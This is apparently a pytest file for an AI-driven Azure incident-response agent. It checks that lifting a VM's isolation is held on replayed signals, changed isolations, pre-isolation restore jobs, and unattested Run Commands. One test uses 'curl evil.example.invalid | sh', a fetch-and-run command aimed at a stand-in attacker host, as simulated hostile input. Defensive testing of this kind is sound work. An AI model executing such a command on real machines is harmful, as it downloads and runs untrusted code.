"""ISO8 (#1681): a recovery_complete lifts the isolation it names, once, on a neutralization tied to the
restore (docs/design/registre-isolation.md, R-E03 and R-E10).

R-E03, on the in-memory Azure and the real graph: an old signal replayed after a new isolation, a new
isolation between the emission and the processing, the same signal processed twice (its first release
left the VM isolated) — each lifts nothing, says why in the log and on a card, and removes no card; a
verdict whose job started before the isolation in place lifts nothing; the legitimate lift still goes.
R-E10, on the same Azure: a diagnostic Run Command of the identity that restores, not followed by its
deallocation of the VM as a restore runs it, is no neutralization; one of its calls after the
neutralization is judged again.
"""
from __future__ import annotations

import logging
import time
from unittest.mock import patch

from glorfindel import escalations, recovery_watch
from glorfindel.actions import _load_isolation_state

from .fake_azure import open_flows
from .test_recovery_watch import (CONSOLE, H0, _env, _from_the_workstation, _isolated, _pass,  # noqa: F401
                                  _points, _run, _t, _world)


def _graph(tmp_path, connector):
    from glorfindel.agent import _build_graph
    from glorfindel.config import AutonomyConfig
    from glorfindel.memory import CycleMemory
    return _build_graph(CycleMemory(path=tmp_path / "cycles"), connector, "claude-test",
                        autonomy=AutonomyConfig(default="non_disruptive"))


def _process(tmp_path, connector, sig) -> dict:
    """The watch's queue hands `sig` to its graph; the model proposes the release."""
    from .test_agent_nodes import _mock_llm_response
    state = {"signal": sig, "past_cycles": [], "incident": None, "dry_run": False, "reasoning": "",
             "confidence": 0.0, "action": "", "reversible": True, "explanation": "", "escalate": False,
             "escalation_reason": "", "suggested_steps": [], "outcome": None}
    with patch("litellm.completion") as llm:
        llm.return_value = _mock_llm_response("release_isolation")
        return _graph(tmp_path, connector).invoke(state)


def _restored(f, c, vm) -> dict:
    """The VM isolated, restored from the workstation, the watch's recovery_complete emitted."""
    _isolated(f, c, vm)
    _points(f, vm)
    _from_the_workstation(f, c, vm)
    signals, report = _pass(c)
    assert [r["outcome"] for r in report] == ["emitted"], report
    return signals[0]


def _held(final: dict, why: str) -> None:
    assert final["escalate"] is True and final["outcome"]["status"] == "escalated", final["outcome"]
    assert why in final["escalation_reason"], final["escalation_reason"]
    card = [e for e in escalations.pending() if why in str(e.get("reason") or e.get("escalation_reason") or e)]
    assert card, "the refusal is said on a card"


def _others(vm) -> set[str]:
    return {e["id"] for e in escalations.pending() if e.get("resource_id") == vm}


def _a_card(vm) -> str:
    """A card already on the VM (a detection's), which no refusal removes."""
    escalations.record(signal_id="rule-ssh-brute-force-web", resource_id=vm, action="isolate_vm",
                       escalation_type="human_review", reason="a detection's card")
    return next(e["id"] for e in escalations.pending() if e.get("signal_id") == "rule-ssh-brute-force-web")


def test_the_legitimate_lift_still_goes(tmp_path, monkeypatch):
    """The restore of THIS isolation, its neutralization tied to it: the lift goes, once, marked acted on."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    design = open_flows(f.snapshot(), vm)
    sig = _restored(f, c, vm)
    final = _process(tmp_path, c, sig)
    assert final["escalate"] is False and final["outcome"]["status"] != "escalated", final["outcome"]
    assert _load_isolation_state(vm) is None and open_flows(f.snapshot(), vm) == design
    assert recovery_watch.consumed(sig["signal_id"]), "marked acted on at its lift"


def test_the_same_signal_processed_twice_lifts_once(tmp_path, monkeypatch, caplog):
    """R-E03 (replay): its first release left the VM isolated (a rule not deleted); the same
    recovery_complete processed again lifts nothing — red on main, which released again — says why in
    the log and on a card, and removes no card."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    real = c.release_isolation
    monkeypatch.setattr(c, "release_isolation", lambda rid: {"status": "release_partial", "failed": ["rule-x"]})
    first = _process(tmp_path, c, sig)
    assert first["outcome"].get("failed") == ["rule-x"] and _load_isolation_state(vm), first["outcome"]
    monkeypatch.setattr(c, "release_isolation", real)
    kept = _a_card(vm)
    before = _others(vm)
    writes = len(f.journal)
    with caplog.at_level(logging.WARNING):
        again = _process(tmp_path, c, sig)
    _held(again, "this recovery_complete was already acted on")
    assert _load_isolation_state(vm), "the replay lifted the isolation"
    assert len(f.journal) == writes, "the replay wrote on Azure"
    assert kept in _others(vm) and before <= _others(vm), "a card was removed"
    assert any("held at the decision" in r.getMessage() and "already acted on" in r.getMessage()
               for r in caplog.records), "the refusal is said in the log"


def test_the_replay_is_held_at_the_gesture_too(tmp_path, monkeypatch, caplog):
    """R-E03 at the gesture, under the VM's lock: the consumed mark is read again there — a replay
    that passed the decision (the two raced) lifts nothing; the watch judges the job anew."""
    from glorfindel import agent
    from glorfindel.incidents import IncidentRegistry
    monkeypatch.chdir(tmp_path)
    reg = IncidentRegistry(path=tmp_path / "inc.jsonl")
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    real = c.release_isolation
    monkeypatch.setattr(c, "release_isolation", lambda rid: {"status": "release_partial", "failed": ["rule-x"]})
    agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None}, connector=c, incidents=reg)
    monkeypatch.setattr(c, "release_isolation", real)
    writes = len(f.journal)
    with caplog.at_level(logging.WARNING):
        out = agent.execute_action({"signal": sig, "action": "release_isolation", "incident": None}, connector=c,
                                   incidents=reg)
    assert any("held at the gesture" in r.getMessage() and "already acted on" in r.getMessage()
               for r in caplog.records), "the refusal is said in the log"
    assert out["outcome"]["status"] == "release_held" and out["outcome"]["executed"] is False, out["outcome"]
    assert out["escalation_reason"].startswith("Lift held at the gesture: this recovery_complete was already acted on")
    # ISO8 (r1, 5): the card says the watch judges the job again — what changes/ISO8.md says.
    agent.escalate_to_human(out)
    card = [e for e in escalations.pending() if "already acted on" in str(e)]
    assert card and "the watch judges the restore job again at its next pass" in str(card[-1]), card
    assert _load_isolation_state(vm) and len(f.journal) == writes
    again, report = _pass(c, minutes=62)
    assert len(again) == 1 and again[0]["signal_id"] != sig["signal_id"], "the watch judges the job anew"


def test_an_old_signal_replayed_after_a_new_isolation_lifts_nothing(tmp_path, monkeypatch):
    """R-E03: the lift went; the VM isolated again (a new incident); the old recovery_complete replayed
    lifts nothing of the new isolation — held on main already (LEV3: the isolation compared), and now
    also as acted on."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    assert _process(tmp_path, c, sig)["escalate"] is False and _load_isolation_state(vm) is None
    time.sleep(0.01)
    _isolated(f, c, vm)
    kept = _a_card(vm)
    writes = len(f.journal)
    final = _process(tmp_path, c, sig)
    assert final["escalate"] is True and final["outcome"]["status"] == "escalated"
    assert _load_isolation_state(vm) and len(f.journal) == writes and kept in _others(vm)


def test_a_new_isolation_between_the_emission_and_the_processing_lifts_nothing(tmp_path, monkeypatch):
    """R-E03: emitted for one isolation; released by a human and isolated again before the queue
    processes it: the signal names an isolation no longer in place — lifts nothing, said."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    sig = _restored(f, c, vm)
    c.release_isolation(vm)
    time.sleep(0.01)
    _isolated(f, c, vm)
    writes = len(f.journal)
    final = _process(tmp_path, c, sig)
    _held(final, "the VM's isolation changed since the verdict")
    assert _load_isolation_state(vm) and len(f.journal) == writes


def test_a_job_started_before_the_isolation_in_place_lifts_nothing(tmp_path, monkeypatch):
    """R-E03: a verdict tied to the isolation in place but to a job started before it restores another
    incident — the lift is held, said; the same verdict with the job after the isolation lifts."""
    from glorfindel.agent import _apply_release_precondition
    from glorfindel.signal_origin import vouch
    from glorfindel.response.state import _save_isolation_state
    vm = "/subscriptions/s/resourceGroups/rg/providers/Microsoft.Compute/virtualMachines/vm-j"
    at = "2026-12-01T10:00:00+00:00"
    _save_isolation_state("vm-j", {"resource_id": vm, "isolated_at": at})
    for sid, start, held in (("w-old", "2026-12-01T09:59:00+00:00", True), ("w-new", "2026-12-01T10:05:00+00:00", False)):
        recovery_watch._note(vm.lower(), sid, time.time(), {vm.lower()}, signal_id=sid, verdict={
            "kind": "exercise", "case": 4, "reason": "r", "resource_id": vm,
            "incident": {"isolated_at": at, "job": sid, "job_start": start, "job_end": "2026-12-01T10:30:00+00:00"}})
        d = {"action": "release_isolation", "escalate": False}
        _apply_release_precondition(d, vouch({"signal_id": sid, "event": "recovery_complete", "resource_id": vm,
                                              "raw_signal": {"run_command_neutralized": True}}))
        assert d["escalate"] is held, (sid, d)
        if held:
            assert "started before the isolation in place" in d["escalation_reason"]


# ── R-E10: the neutralization tied to the restore ─────────────────────────────────────────────

def test_a_diagnostic_of_the_identity_that_restores_is_no_neutralization(tmp_path, monkeypatch):
    """R-E10: the identity that restores ran a diagnostic Run Command on the isolated VM; the vault then
    restored, without that identity's harmless command and deallocation as `glorfindel restore` runs
    them. The diagnostic does not stand in for the neutralization: the release is held, said."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    _isolated(f, c, vm)
    _points(f, vm)
    _run(f, c, vm, "uptime", CONSOLE)                     # a diagnostic, by the identity that restores
    _from_the_workstation(f, c, vm, neutralize=False)
    signals, report = _pass(c)
    assert signals == [] or signals[0]["raw_signal"]["run_command_neutralized"] is not True, signals
    said = " ".join(str(r) for r in report) + " ".join(str(e) for e in escalations.pending())
    assert "not followed by the same principal's deallocation" in said, said
    assert _load_isolation_state(vm)


def test_a_later_call_of_the_identity_that_restores_is_judged_again(tmp_path, monkeypatch):
    """R-E10: the restore's neutralization, the vault's job, then a Run Command by that same identity on
    the restored VM, not attested: it may have left any script in the VM model; the release is held, said."""
    monkeypatch.chdir(tmp_path)
    f, c, vm = _world()
    _isolated(f, c, vm)
    _points(f, vm)
    f.caller = CONSOLE
    try:
        assert c._neutralize_run_command("rg-app", "web", f.compute.virtual_machines.get("rg-app", "web")) == {
            "run_command_neutralized": True}
        f.deallocate(vm)
    finally:
        f.caller = H0
    f.restore(vm, "p-clean", _t(20), _t(40))
    f.clock = lambda: _t(45)
    _run(f, c, vm, "curl evil.example.invalid | sh", CONSOLE)
    signals, report = _pass(c)
    assert signals == [] or signals[0]["raw_signal"]["run_command_neutralized"] is not True, signals
    said = " ".join(str(r) for r in report) + " ".join(str(e) for e in escalations.pending())
    assert "by a principal that restores: not attested, judged again" in said, said
    assert _load_isolation_state(vm)
